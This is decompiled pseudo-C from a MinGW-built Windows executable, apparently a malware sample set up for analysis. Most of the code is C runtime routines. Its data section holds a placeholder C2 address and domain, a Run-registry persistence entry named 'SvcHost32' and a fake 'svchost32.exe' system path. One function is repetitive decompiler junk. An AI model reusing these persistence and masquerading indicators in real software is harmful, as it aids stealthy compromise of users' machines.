    unsigned int *iter;  // r9
    unsigned int *v15;  // rsi
    unsigned long long v16;  // rax
    unsigned int *v17;  // rdi
    unsigned int *v18;  // rsi
    unsigned int v3;  // eax
    unsigned int v4;  // ebx
    unsigned int i;  // r12d
    st_140006e00_0 *v6;  // rax
    unsigned int *v7;  // rdi
    unsigned int *v8;  // rdi
    unsigned long long n;  // rsi
    unsigned int *j;  // rsi

    v1 = a0->field_8;
    v2 = (int)(a1) >> 5;
    v3 = a0->field_c;
    v4 = a0->field_14 + (unsigned int)v2;
    i = v4 + 1;
    if ((int)i > a0->field_c)
    {
        do
        {
            v3 *= 2;
            v1 += 1;
        } while ((int)i > (int)v3);
    }
    v6 = sub_140006810(v1);
    if (!v6)
        return v6;
    v7 = &v6->field_18;
    v8 = v7;
    if ((int)v2 > 0)
    {
        n = v2 * 4;
        v8 = (char *)v7 + n;
        memset(v7, 0, n);
    }
    j = &a0->field_18;
    v11 = &j[a0->field_14];
    v12 = (char)a1 & 31;
    if (a1 & 31)
    {
        v13 = 0;
        iter = v8;
        do
        {
            iter += 1;
            v15 = j + 1;
            *(unsigned int *)((char *)iter - 4) = *j << (v12 & 31) | v13;
            v13 = (unsigned int)(*(int *)((char *)v15 - 4)) >> ((char)(32 - v12) & 31);
            j = v15;
        } while (j < v11);
        v16 = (v11 - a0 - 25 >> 2) * 4 + 4;
        if (v11 < (char *)&a0->field_18 + 1)
            v16 = 4;
        *(unsigned int *)((char *)v8 + v16) = v13;
        if (v13)
        {
            v6->field_14 = i;
            sub_140006910(a0);
            return v6;
        }
    }
    else
    {
        do
        {
            *v8 = *j;
            v17 = v8 + 1;
            v18 = j + 1;
            if (v18 >= v11)
                break;
            *v17 = *v18;
            v8 = v17 + 1;
            j = v18 + 1;
        } while (j < v11);
    }
    v6->field_14 = v4;
    sub_140006910(a0);
    return v6;
}


typedef struct st_140006f30_0 {
    char padding_0[20];
    int field_14;
} st_140006f30_0;


int sub_140006f30(unsigned int *a0, st_140006f30_0 *a1)
{
    unsigned long v1;  // rax
    unsigned int v2;  // r9d
    unsigned long long v3;  // r8
    unsigned int *v4;  // rcx
    unsigned int *v5;  // rax
    unsigned int *v6;  // rdx

    v1 = a1->field_14;
    v2 = a0[5] - v1;
    if (a0[5] != (unsigned int)v1)
        return v2;
    v3 = v1 * 4;
    v4 = a0 + 6;
    v5 = (char *)v4 + v3;
    v6 = &a1->padding_0[v3 + 24];
    while (1)
    {
        v5 = (char *)v5 - 4;
        v6 = (char *)v6 - 4;
        if (*v5 != *v6)
        {
            return -(*v5 < *v6) | 1;
        }
        else if (v4 >= v5)
        {
            return v2;
        }
    }
}


typedef struct st_140006f80_0 {
    unsigned int field_0;
    char padding_4[4];
    unsigned int field_8;
    char padding_c[8];
    int field_14;
    unsigned int field_18;
    char field_19;
} st_140006f80_0;


void* sub_140006f80(st_140006f80_0 *a0, st_140006f80_0 *a1)
{
    unsigned long v1;  // rax
    st_140006f80_0 *v2;  // rbx
    void* v11;  // rax
    unsigned long long v12;  // 4102
    st_140006f80_0 *v13;  // rsi
    void* v14;  // r9
    unsigned long v15;  // rax
    unsigned int *v16;  // r13
    unsigned long v17;  // r12
    unsigned long long v18;  // rcx
    unsigned long long v19;  // rdx
    unsigned int v20;  // r10d
    st_140006f80_0 *v3;  // rsi
    unsigned int *v21;  // r11
    unsigned long long i;  // r8
    unsigned long long v23;  // rax
    unsigned int v24;  // edi
    unsigned long long v25;  // r14
    unsigned long long v26;  // rax
    unsigned int *v27;  // r13
    unsigned int *v28;  // r8
    unsigned int *iter;  // rbx
    unsigned int *j;  // rcx
    unsigned long long v4;  // rdx
    unsigned int *v31;  // rcx
    unsigned long long v32;  // rax
    unsigned int *v33;  // rax
    unsigned long long v34;  // r14
    unsigned int *v35;  // rax
    unsigned int *v5;  // rcx
    unsigned int *v6;  // rax
    unsigned int *v7;  // rdx
    unsigned int v8;  // edi
    st_140006f80_0 *v9;  // rsi
    st_140006f80_0 *v10;  // rbx

    v1 = a1->field_14;
    v2 = a0;
    v3 = a1;
    if (a0->field_14 == (unsigned int)v1)
    {
        v4 = v1 * 4;
        v5 = &a0->field_18;
        v6 = (char *)v5 + v4;
        v7 = (char *)v3 + v4 + 24;
        while (1)
        {
            v6 = (char *)v6 - 4;
            v7 = (char *)v7 - 4;
            if (*v6 != *v7)
                break;
            if (v5 >= v6)
            {
                v11 = sub_140006810(0);
                if (v11)
                {
                    *(unsigned long long *)&v11[20] = 1;
                    return v11;
                }
                return v11;
            }
        }
        v8 = 1;
        v9 = v3;
        v10 = v2;
        if (*v6 >= *v7)
            goto LABEL_140006fde;
    }
    else
    {
        v8 = 1;
        v12 = _ccall(8, 7, a0->field_14, v1 & 0xffffffff, 0);
        v9 = v3;
        v10 = v2;
        if (!(v12 & 1))
        {
LABEL_140006fde:
            v8 = 0;
            v9 = v2;
            v10 = v3;
        }
    }
    v13 = v9;
    v14 = sub_140006810(v13->field_8);
    if (!v14)
        return v14;
    *(unsigned int *)&v14[16] = v8;
    v15 = v13->field_14;
    v16 = &v13->field_18;
    v17 = v14 + 24;
    v18 = 24;
    v19 = 0;
    v20 = v15;
    v21 = &v16[v15];
    i = &(&v10->field_0)[v10->field_14 + 6];
    do
    {
        v23 = *(int *)((char *)v13 + v18) - *(int *)((char *)v10 + v18) - v19;
        *(unsigned int *)((char *)v14 + v18) = v23;
        v18 += 4;
        v24 = v23;
        v19 = (unsigned int)(v23 >> 32) & 1;
    } while (v18 + (char *)v10 < i);
    v25 = i - (char *)v10 - 25 >> 2;
    v26 = v25 * 4 + 4;
    if ((char *)&v10->field_18 + 1 > i)
        v26 = 4;
    v27 = (char *)v16 + v26;
    v28 = v17 + v26;
    iter = v28;
    j = v27;
    if (j < v21)
    {
        do
        {
            v31 = j + 1;
            iter += 1;
            v32 = *j - v19;
            *(unsigned int *)((char *)iter - 4) = v32;
            v24 = v32;
            v19 = (unsigned int)(v32 >> 32) & 1;
            j = v31;
        } while (j < v21);
        v33 = (char *)v28 + ((char *)v21 - 1 - v27 & 0xfffffffffffffffc);
    }
    else
    {
        v34 = v25 * 4;
        if ((char *)&v10->field_18 + 1 > i)
            v34 = 0;
        v33 = v17 + v34;
    }
    if (!v24)
    {
        do
        {
            v35 = v33;
            v20 -= 1;
            v33 = (char *)v35 - 4;
        } while (!*(int *)((char *)v35 - 4));
    }
    *(unsigned int *)&v14[20] = v20;
    return v14;
}


typedef struct st_140007150_0 {
    char padding_0[20];
    int field_14;
} st_140007150_0;


double sub_140007150(st_140007150_0 *a0, unsigned int *a1)
{
    unsigned long v1;  // r11
    unsigned int *v2;  // r10
    char v11;  // cl
    unsigned int v3;  // r9d
    unsigned long v4;  // rsi
    unsigned int v5;  // edi
    unsigned int v6;  // ebx
    unsigned long v7;  // rdx
    unsigned long v8;  // rdx
    unsigned long long v9;  // rax
    unsigned int v10;  // r8d

    v1 = a0 + 1;
    v2 = v1 + a0->field_14 * 4;
    v3 = *(int *)((char *)v2 - 4);
    v4 = (char *)v2 - 4;
    v5 = (unsigned int)(ExpCmpNE(v3, 0) ? 63 - Clz(v3) : a0 & 0xffffffff) ^ 31;
    *a1 = 32 - v5;
    if ((int)v5 > 10)
    {
        v6 = v5 - 11;
        if (v1 < v4)
        {
            v7 = *(int *)((char *)v2 - 8);
            if (!v6)
                goto LABEL_1400071e7;
            v8 = (unsigned int)v7 << ((char)v6 & 31);
            v9 = (v3 << ((char)v6 & 31) | (unsigned int)v7 >> ((char)(32 - v6) & 31) | 0x3ff00000) * 0x100000000;
            if (v1 < (char *)v2 - 8)
                return __longlong_as_double((unsigned long long)(v3 << ((char)v6 & 31) | (unsigned int)v7 >> ((char)(32 - (unsigned long long)v6) & 31) | 0x3ff00000) * 0x100000000 | (unsigned long long)((unsigned int)v7 << ((char)v6 & 31) | (unsigned int)(*(int *)((char *)v2 - 12)) >> ((char)(32 - (unsigned long long)v6) & 31)));
        }
        else
        {
            v7 = 0;
            if (v5 != 11)
                return __longlong_as_double((unsigned long long)((unsigned int)((unsigned long long)v3 << ((char)v6 & 31)) | 0x3ff00000) * 0x100000000);
LABEL_1400071e7:
            v9 = (v3 | 0x3ff00000) * 0x100000000;
            v8 = v7;
        }
        return __longlong_as_double(v9 | v8);
    }
    else
    {
        v10 = 0;
        v11 = 11 - v5;
        if (v1 < v4)
            v10 = (unsigned int)(*(int *)((char *)v2 - 8)) >> (v11 & 31);
        return __longlong_as_double((unsigned long long)(v3 >> (v11 & 31) | 0x3ff00000) * 0x100000000 | (unsigned long long)((unsigned int)((unsigned long long)v3 << ((char)v5 + 21 & 31)) | v10));
    }
}


typedef struct st_140007260_1 {
    char padding_0[20];
    int field_14;
    unsigned int field_18;
    unsigned int field_1c;
} st_140007260_1;


st_140007260_1 * sub_140007260(double a0, unsigned int *a1, unsigned int *a2)
{
    st_140007260_1 *v1;  // rdx
    unsigned long v2;  // rax
    unsigned long v11;  // rcx
    unsigned int v12;  // ecx
    unsigned int v3;  // ecx
    unsigned int v4;  // ecx
    unsigned int v5;  // r9d
    unsigned int v6;  // r10d
    unsigned int v7;  // r8d
    unsigned int v8;  // eax
    int v9;  // eax
    unsigned int v10;  // ecx

    v1 = sub_140006810(1);
    if (!v1)
        return v1;
    v2 = __double_as_longlong(a0);
    v3 = v2 >> 32;
    v4 = v3 >> 20;
    v5 = v3 & 0xfffff;
    if (v4 & 0x7ff)
        v5 |= 0x100000;
    v6 = v4 & 0x7ff;
    if ((unsigned int)v2)
    {
        v7 = (!(v2 & 0xffffffff) ? 32 : (unsigned int)CtzNat(v2 & 0xffffffff));
        v8 = (unsigned int)v2 >> ((char)v7 & 31);
        if (v7)
        {
            v8 |= (unsigned int)(v5 << ((char)(32 - v7) & 31));
            v5 >>= (char)v7 & 31;
        }
        v1->field_18 = v8;
        v9 = 2 - (v5 < 1);
        v1->field_1c = v5;
        v1->field_14 = v9;
        if (v6)
        {
            *a1 = v6 + v7 - 1075;
            *a2 = 53 - v7;
            return v1;
        }
    }
    else
    {
        v9 = 1;
        v10 = (!v5 ? 32 : CtzNat(v5));
        v1->field_14 = 1;
        v7 = v10 + 32;
        v1->field_18 = v5 >> ((char)v10 & 31);
        if (v6)
        {
            *a1 = v6 + v7 - 1075;
            *a2 = 53 - v7;
            return v1;
        }
    }
    v11 = v9;
    v12 = (ExpCmpNE((&v1->field_14)[v11], 0) ? 63 - Clz((&v1->field_14)[v11]) : v11 & 0xffffffff);
    *a1 = v7 - 1074;
    *a2 = v9 * 32 - (v12 ^ 31);
    return v1;
}



char * sub_140007380(char *a0, char *a1)
{
    char *iter;  // rax
    char *node;  // rcx
    char v3;  // dl
    char i;  // dl

    iter = a0;
    node = a1 + 1;
    v3 = *a1;
    *iter = v3;
    if (v3)
    {
        do
        {
            i = *node;
            iter += 1;
            node += 1;
            *iter = i;
        } while (i);
    }
    return iter;
}



char * sub_1400073b0(char *a0, char *a1)
{
    char *v1;  // r8
    char *v2;  // rax

    v1 = 0;
    v2 = a0;
    if (a1)
    {
        do
        {
            if (!*v2)
                break;
            v2 += 1;
            v1 = v2 - a0;
        } while (v1 < a1);
    }
    return v1;
}



unsigned long long sub_1400073e0(unsigned short *a0, unsigned long long a1)
{
    unsigned long long v1;  // r8

    v1 = 0;
    if (!a1)
        return a1;
    while (a0[v1])
    {
        v1 += 1;
        if (a1 == v1)
            return a1;
    }
    return v1;
}


extern unsigned long long __imp__fmode;

long long sub_140007410(void)
{
    return __imp__fmode;
}


extern unsigned long long __imp__commode;

long long sub_140007420(void)
{
    return __imp__commode;
}


typedef struct st_140007430_0 {
    char padding_0[24];
    unsigned int field_18;
} st_140007430_0;


void sub_140007430(st_140007430_0 *a0)
{
    long long v1;  // rax

    if (a0 >= (unsigned long long)sub_140007530(0) && a0 <= (unsigned long long)sub_140007530(19))
    {
        v1 = sub_140007530(0);
        _lock((unsigned int)(&a0->padding_0[-1 * v1] >> 4) * 2863311531 + 16, v1);
        a0->field_18 = a0->field_18 | 0x8000;
        return;
    }
    EnterCriticalSection(&a0[1].padding_0[20]);
    return;
}


typedef struct st_1400074a0_0 {
    char padding_0[24];
    unsigned int field_18;
} st_1400074a0_0;


void sub_1400074a0(st_1400074a0_0 *a0)
{
    if (a0 >= (unsigned long long)sub_140007530(0) && a0 <= (unsigned long long)sub_140007530(19))
    {
        a0->field_18 = a0->field_18 & 0xffff7fff;
        _unlock((unsigned int)(&a0->padding_0[-1 * sub_140007530(0)] >> 4) * 2863311531 + 16);
        return;
    }
    LeaveCriticalSection(&a0[1].padding_0[20]);
    return;
}


extern unsigned long long g_14000cb60;

long long sub_140007510(void)
{
    return g_14000cb60;
}


extern char g_14000cb60;

void sub_140007520(unsigned long a0)
{
    InterlockedExchange64(&g_14000cb60, a0);
    return;
}


long long sub_140007530(unsigned int a0)
{
    return __iob_func() + a0 * 48;
}



unsigned int sub_140007560(char *a0, Char a1, unsigned int a2, int a3)
{
    unsigned int v3;  // eax
    unsigned int v0;  // [bp-0xc]
    Char v2;  // [bp+0x10]

    v2 = a1;
    if (a2)
    {
        v0 = 0;
        v3 = WideCharToMultiByte(a2, 0, &v2, 1, a0, a3, NULL, &v0);
        if (v3 && !v0)
            return v3;
    }
    else if (a1 <= 0xff)
    {
        *a0 = a1;
        return 1;
    }
    errno = 42;
    return 0xffffffff;
}



int sub_1400075f0(char *a0, Char a1)
{
    unsigned int v2;  // eax
    char v0;  // [bp-0x2d]

    if (!a0)
        a0 = &v0;
    v2 = ___mb_cur_max_func();
    return sub_140007560(a0, a1, ___lc_codepage_func(), v2);
}


typedef struct st_140007640_0 {
    unsigned short field_0;
} st_140007640_0;


unsigned long long sub_140007640(char *a0, st_140007640_0 **a1, unsigned long long a2)
{
    unsigned long long i;  // r14
    char *v3;  // r15
    unsigned int v4;  // ebx
    unsigned int v5;  // eax
    unsigned short *iter;  // r13
    unsigned int v7;  // esi
    unsigned int v8;  // eax
    unsigned long v9;  // rax
    unsigned int v10;  // eax
    char v0[13];  // [bp-0x4d]

    i = 0;
    v3 = a0;
    v4 = ___lc_codepage_func();
    v5 = ___mb_cur_max_func();
    iter = *a1;
    v7 = v5;
    if (!iter)
        return 0;
    if (v3)
    {
        if (a2)
        {
            do
            {
                v8 = sub_140007560(v3, *iter, v4, v7);
                if ((int)v8 <= 0)
                    return 0xffffffffffffffff;
                v9 = v8;
                v3 = &v3[v9];
                i += v9;
                if (!*(v3 - 1))
                {
                    *a1 = 0;
                    return i - 1;
                }
                iter += 1;
            } while (i < a2);
        }
        *a1 = iter;
        return i;
    }
    while (1)
    {
        v10 = sub_140007560(v0, *iter, v4, v7);
        if ((int)v10 <= 0)
            return 0xffffffffffffffff;
        if (!*(&v0[v10] - 1))
            return i + v10 - 1;
        iter += 1;
        i += v10;
    }
}



unsigned int sub_140007750(unsigned short *a0, Byte *a1, unsigned long long a2, void* a3, unsigned int a4, unsigned int a5)
{
    unsigned int v4;  // eax
    char v5;  // dl
    Byte *v6;  // r8
    unsigned short *v0;  // [bp-0x38]
    int v1;  // [bp-0x30]
    Byte v2;  // [bp-0x1c]

    if (!a1)
    {
        return 0;
    }
    else if (a2)
    {
        v4 = *(int *)a3;
        v5 = *a1;
        *(unsigned int *)a3 = 0;
        v2 = v4;
        if (!v5)
        {
            *a0 = 0;
            return 0;
        }
        if (a5 > 1)
        {
            if (!v2)
            {
                if (!IsDBCSLeadByteEx(a4, v5))
                    goto LABEL_140007800;
                if (a2 == 1)
                {
                    *(Byte *)a3 = *a1;
                    return 0xfffffffe;
                }
                v0 = a0;
                v6 = a1;
                v1 = 1;
            }
            else
            {
                (&v2)[1] = v5;
                v6 = &v2;
                v1 = 1;
                v0 = a0;
            }
            if (MultiByteToWideChar(a4, MB_ERR_INVALID_CHARS, v6, 2, v0, v1))
                return 2;
        }
        else
        {
LABEL_140007800:
            if (!a4)
            {
                *a0 = *a1;
                return 1;
            }
            else if (MultiByteToWideChar(a4, MB_ERR_INVALID_CHARS, a1, 1, a0, 1))
            {
                return 1;
            }
        }
        errno = 42;
        return 0xffffffff;
    }
    else
    {
        return 0xfffffffe;
    }
}


extern void g_14000cb78;

int sub_1400078a0(unsigned short *a0, Byte *a1, unsigned long long a2, void* a3)
{
    void* v2;  // rsi
    unsigned int v3;  // eax
    unsigned int v4;  // eax
    void* v5;  // r9
    unsigned short v0;  // [bp-0x3a]

    v0 = 0;
    v2 = a3;
    if (!a0)
        a0 = &v0;
    v3 = ___mb_cur_max_func();
    v4 = ___lc_codepage_func();
    v5 = &g_14000cb78;
    if (!v2)
        v2 = v5;
    return sub_140007750(a0, a1, a2, v2, v4, v3);
}


extern void g_14000cb74;

unsigned long long sub_140007910(unsigned short *a0, unsigned long long *a1, unsigned long long a2, void* a3)
{
    unsigned short *v2;  // r15
    unsigned int v3;  // r13d
    unsigned int v4;  // r12d
    unsigned long long v5;  // rdx
    unsigned long long v6;  // r14
    unsigned int v7;  // eax
    unsigned long v8;  // rax
    unsigned long long v9;  // r14
    unsigned int v10;  // eax
    unsigned short v0[5];  // [bp-0x4a]

    v2 = a0;
    if (!a3)
        a3 = &g_14000cb74;
    v3 = ___lc_codepage_func();
    v4 = ___mb_cur_max_func();
    if (!a1)
        return 0;
    v5 = *a1;
    if (v5)
    {
        if (v2)
        {
            v6 = 0;
            if (!a2)
                return 0;
            while (1)
            {
                v7 = sub_140007750(v2, v5, a2 - v6, a3, v3, v4);
                if ((int)v7 <= 0)
                    break;
                v8 = v7;
                v2 += 1;
                v6 += v8;
                v5 = *a1 + v8;
                *a1 = v5;
                if (v6 >= a2)
                    return v6;
            }
            if (v6 >= a2 || v7)
                return v6;
            *a1 = 0;
            return v6;
        }
        else
        {
            v9 = 0;
            v0 = (unsigned short (16 bits)[5])0;
            while (1)
            {
                v10 = sub_140007750(v0, v5 + v9, v4, a3, v3, v4);
                if ((int)v10 <= 0)
                    break;
                v5 = *a1;
                v9 += v10;
            }
            return v9;
        }
    }
    return 0;
}


extern void g_14000cb70;

int sub_140007a30(Byte *a0, unsigned long long a1, void* a2)
{
    void* v2;  // rbx
    unsigned int v3;  // eax
    unsigned int v4;  // eax
    unsigned short v0;  // [bp-0x2a]

    v2 = a2;
    v0 = 0;
    v3 = ___mb_cur_max_func();
    v4 = ___lc_codepage_func();
    if (!v2)
        v2 = &g_14000cb70;
    return sub_140007750(&v0, a0, a1, v2, v4, v3);
}



void sub_140007c5f(void)
{
    void* v1;  // rax

    *(int *)v1 = *(int *)v1 + 1;
    *(char *)v1 = *(char *)v1 + (char)v1;
    *(char *)v1 = *(char *)v1 + (char)v1;
    *(char *)v1 = *(char *)v1 + (char)v1;
    *(char *)v1 = *(char *)v1 + (char)v1;
    *(char *)v1 = *(char *)v1 + (char)v1;
    *(char *)v1 = *(char *)v1 + (char)v1;
    *(char *)v1 = *(char *)v1 + (char)v1;
    *(char *)v1 = *(char *)v1 + (char)v1;
    *(char *)v1 = *(char *)v1 + (char)v1;
    *(char *)v1 = *(char *)v1 + (char)v1;
    *(char *)v1 = *(char *)v1 + (char)v1;
    *(char *)v1 = *(char *)v1 + (char)v1;
    *(char *)v1 = *(char *)v1 + (char)v1;
    *(char *)v1 = *(char *)v1 + (char)v1;
    *(char *)v1 = *(char *)v1 + (char)v1;
    *(char *)v1 = *(char *)v1 + (char)v1;
    *(char *)v1 = *(char *)v1 + (char)v1;
    *(char *)v1 = *(char *)v1 + (char)v1;
    *(char *)v1 = *(char *)v1 + (char)v1;
    *(char *)v1 = *(char *)v1 + (char)v1;
    *(char *)v1 = *(char *)v1 + (char)v1;
    *(char *)v1 = *(char *)v1 + (char)v1;
    *(char *)v1 = *(char *)v1 + (char)v1;
    *(char *)v1 = *(char *)v1 + (char)v1;
    *(char *)v1 = *(char *)v1 + (char)v1;
    *(char *)v1 = *(char *)v1 + (char)v1;
    *(char *)v1 = *(char *)v1 + (char)v1;
    *(char *)v1 = *(char *)v1 + (char)v1;
    *(char *)v1 = *(char *)v1 + (char)v1;
    *(char *)v1 = *(char *)v1 + (char)v1;
    *(char *)v1 = *(char *)v1 + (char)v1;
    *(char *)v1 = *(char *)v1 + (char)v1;
    *(char *)v1 = *(char *)v1 + (char)v1;
    *(char *)v1 = *(char *)v1 + (char)v1;
    *(char *)v1 = *(char *)v1 + (char)v1;
    *(char *)v1 = *(char *)v1 + (char)v1;
    *(char *)v1 = *(char *)v1 + (char)v1;
    *(char *)v1 = *(char *)v1 + (char)v1;
    *(char *)v1 = *(char *)v1 + (char)v1;
    *(char *)v1 = *(char *)v1 + (char)v1;
    *(char *)v1 = *(char *)v1 + (char)v1;
    *(char *)v1 = *(char *)v1 + (char)v1;
    *(char *)v1 = *(char *)v1 + (char)v1;
    *(char *)v1 = *(char *)v1 + (char)v1;
    *(char *)v1 = *(char *)v1 + (char)v1;
    *(char *)v1 = *(char *)v1 + (char)v1;
    *(char *)v1 = *(char *)v1 + (char)v1;
    *(char *)v1 = *(char *)v1 + (char)v1;
    *(char *)v1 = *(char *)v1 + (char)v1;
    *(char *)v1 = *(char *)v1 + (char)v1;
    *(char *)v1 = *(char *)v1 + (char)v1;
    *(char *)v1 = *(char *)v1 + (char)v1;
    *(char *)v1 = *(char *)v1 + (char)v1;
    *(char *)v1 = *(char *)v1 + (char)v1;
    *(char *)v1 = *(char *)v1 + (char)v1;
    *(char *)v1 = *(char *)v1 + (char)v1;
    *(char *)v1 = *(char *)v1 + (char)v1;
    *(char *)v1 = *(char *)v1 + (char)v1;
    *(char *)v1 = *(char *)v1 + (char)v1;
    *(char *)v1 = *(char *)v1 + (char)v1;
    *(char *)v1 = *(char *)v1 + (char)v1;
    *(char *)v1 = *(char *)v1 + (char)v1;
    *(char *)v1 = *(char *)v1 + (char)v1;
    *(char *)v1 = *(char *)v1 + (char)v1;
    *(char *)v1 = *(char *)v1 + (char)v1;
    *(char *)v1 = *(char *)v1 + (char)v1;
    *(char *)v1 = *(char *)v1 + (char)v1;
    *(char *)v1 = *(char *)v1 + (char)v1;
    *(char *)v1 = *(char *)v1 + (char)v1;
    *(char *)v1 = *(char *)v1 + (char)v1;
    *(char *)v1 = *(char *)v1 + (char)v1;
    *(char *)v1 = *(char *)v1 + (char)v1;
    *(char *)v1 = *(char *)v1 + (char)v1;
    *(char *)v1 = *(char *)v1 + (char)v1;
    *(char *)v1 = *(char *)v1 + (char)v1;
    *(char *)v1 = *(char *)v1 + (char)v1;
    *(char *)v1 = *(char *)v1 + (char)v1;
    *(char *)v1 = *(char *)v1 + (char)v1;
    *(char *)v1 = *(char *)v1 + (char)v1;
    *(char *)v1 = *(char *)v1 + (char)v1;
    *(char *)v1 = *(char *)v1 + (char)v1;
    *(char *)v1 = *(char *)v1 + (char)v1;
    *(char *)v1 = *(char *)v1 + (char)v1;
    *(char *)v1 = *(char *)v1 + (char)v1;
    *(char *)v1 = *(char *)v1 + (char)v1;
    *(char *)v1 = *(char *)v1 + (char)v1;
    *(char *)v1 = *(char *)v1 + (char)v1;
    *(char *)v1 = *(char *)v1 + (char)v1;
    *(char *)v1 = *(char *)v1 + (char)v1;
    *(char *)v1 = *(char *)v1 + (char)v1;
    *(char *)v1 = *(char *)v1 + (char)v1;
    *(char *)v1 = *(char *)v1 + (char)v1;
    *(char *)v1 = *(char *)v1 + (char)v1;
    *(char *)v1 = *(char *)v1 + (char)v1;
    *(char *)v1 = *(char *)v1 + (char)v1;
    *(char *)v1 = *(char *)v1 + (char)v1;
    *(char *)v1 = *(char *)v1 + (char)v1;
    *(char *)v1 = *(char *)v1 + (char)v1;
}


/* ==== DATA APPENDIX: initialized data sections (exported by the decompile step) ==== */
/* section .data @ 0x140008000 (512 bytes) */
static const unsigned char data_140008030[] = {0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0x00};
static const unsigned char data_140008050[] = {0xff, 0xff, 0xff, 0xff, 0x00};
static const unsigned char data_140008064[] = {0xc3, 0xbf, 0xff, 0xff, 0xc0, 0x3f, 0x00};
/* bytes 140008001:90 140008003:4001 140008008:0d90 14000800b:4001 140008010:2890 140008013:4001 140008018:6890 14000801b:4001 140008020:607c 140008023:4001 140008040:02 140008060:40 */
/* bytes 14000806c:01 140008074:0e 140008080:a0c1 140008083:4001 140008090:1074 140008093:4001 1400080a0:2074 1400080a3:4001 1400080b0:a074 1400080b3:4001 1400080b8:3074 1400080bb:4001 */
/* bytes 1400080c0:1075 1400080c3:4001 1400080c8:2075 1400080cb:4001 1400080d0:3075 1400080d3:4001 */
/* section .rdata @ 0x140009000 (4096 bytes) */
static const char data_140009000[] = "203.0.113.42";
static const char data_14000900d[] = "c2.malware-sample.test";
static const char data_140009028[] = "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\SvcHost32";
static const char data_140009068[] = "C:\\Windows\\System32\\svchost32.exe";
static const char data_14000908a[] = "[*] Connecting to %s (%s:%d)\x0a";
static const char data_1400090a8[] = "Software\\Microsoft\\Windows\\CurrentVersion\\Run";
static const char data_1400090d6[] = "SvcHost32";
static const char data_140009140[] = "Argument domain error (DOMAIN)";
static const char data_14000915f[] = "Argument singularity (SIGN)";
static const char data_140009180[] = "Overflow range error (OVERFLOW)";
static const char data_1400091a0[] = "Partial loss of significance (PLOSS)";
static const char data_1400091c8[] = "Total loss of significance (TLOSS)";
static const char data_1400091f0[] = "The result is too small to be represented (UNDERFLOW)";
static const char data_140009226[] = "Unknown error";
static const char data_140009238[] = "_matherr(): %s in %s(%g, %g)  (retval=%g)\x0a";
static const unsigned char data_140009264[] = {0x28, 0x86, 0xff, 0xff, 0xdc, 0x85, 0xff, 0xff, 0x74, 0x85, 0xff, 0xff, 0xfc, 0x85, 0xff, 0xff, 0x0c, 0x86, 0xff, 0xff, 0x1c, 0x86, 0xff, 0xff, 0xec, 0x85, 0xff, 0xff, 0x4d, 0x69, 0x6e, 0x67, 0x77, 0x2d, 0x77, 0x36, 0x34, 0x20, 0x72, 0x75, 0x6e, 0x74, 0x69, 0x6d, 0x65, 0x20, 0x66, 0x61, 0x69, 0x6c, 0x75, 0x72, 0x65, 0x3a, 0x0a, 0x00};
static const char data_1400092a0[] = "Address %p has no image-section";
static const char data_1400092c0[] = "  VirtualQuery failed for %d bytes at address %p";
static const char data_1400092f8[] = "  VirtualProtect failed with code 0x%x";
static const char data_140009320[] = "  Unknown pseudo relocation protocol version %d.\x0a";
static const char data_140009358[] = "  Unknown pseudo relocation bit size %d.\x0a";
static const char data_140009388[] = "%d bit pseudo relocation at %p out of range, targeting %p, yielding the value %p.\x0a";
static const unsigned char data_1400093e0[] = {0xb8, 0x8a, 0xff, 0xff, 0xb8, 0x8a, 0xff, 0xff, 0xb8, 0x8a, 0xff, 0xff, 0xb8, 0x8a, 0xff, 0xff, 0xb8, 0x8a, 0xff, 0xff, 0x30, 0x8b, 0xff, 0xff, 0xb8, 0x8a, 0xff, 0xff, 0x70, 0x8b, 0xff, 0xff, 0x30, 0x8b, 0xff, 0xff, 0x0b, 0x8b, 0xff, 0xff, 0x00};
static const char data_140009410[] = "(null)";
static const wchar_t data_140009418[] = L"(null)";
static const unsigned char data_140009430[] = {0x8c, 0xb3, 0xff, 0xff, 0xe0, 0xaf, 0xff, 0xff, 0xe0, 0xaf, 0xff, 0xff, 0x1a, 0xb6, 0xff, 0xff, 0xe0, 0xaf, 0xff, 0xff, 0x45, 0xb5, 0xff, 0xff, 0xe0, 0xaf, 0xff, 0xff, 0x5b, 0xb5, 0xff, 0xff, 0xe0, 0xaf, 0xff, 0xff, 0xe0, 0xaf, 0xff, 0xff, 0xc6, 0xb5, 0xff, 0xff, 0xff, 0xb5, 0xff, 0xff, 0xe0, 0xaf, 0xff, 0xff, 0xa4, 0xb3, 0xff, 0xff, 0xbf, 0xb3, 0xff, 0xff, 0xe0, 0xaf, 0xff, 0xff, 0xd9, 0xb3, 0xff, 0xff, 0xe0, 0xaf, 0xff, 0xff, 0xe0, 0xaf, 0xff, 0xff, 0xe0, 0xaf, 0xff, 0xff, 0xe0, 0xaf, 0xff, 0xff, 0xe0, 0xaf, 0xff, 0xff, 0xe0, 0xaf, 0xff, 0xff, 0xe0, 0xaf, 0xff, 0xff, 0xe0, 0xaf, 0xff, 0xff, 0xe0, 0xaf, 0xff, 0xff, 0xe0, 0xaf, 0xff, 0xff, 0xe0, 0xaf, 0xff, 0xff, 0xe0, 0xaf, 0xff, 0xff, 0xe0, 0xaf, 0xff, 0xff, 0xe0, 0xaf, 0xff, 0xff, 0xe0, 0xaf, 0xff, 0xff, 0xe0, 0xaf, 0xff, 0xff, 0xf4, 0xb3, 0xff, 0xff, 0xe0, 0xaf, 0xff, 0xff, 0x98, 0xb4, 0xff, 0xff, 0xe0, 0xaf, 0xff, 0xff, 0xc7, 0xb4, 0xff, 0xff, 0xf1, 0xb4, 0xff, 0xff, 0x1b, 0xb5, 0xff, 0xff, 0xe0, 0xaf, 0xff, 0xff, 0xca, 0xb1, 0xff, 0xff, 0xe0, 0xaf, 0xff, 0xff, 0xe0, 0xaf, 0xff, 0xff, 0x00};
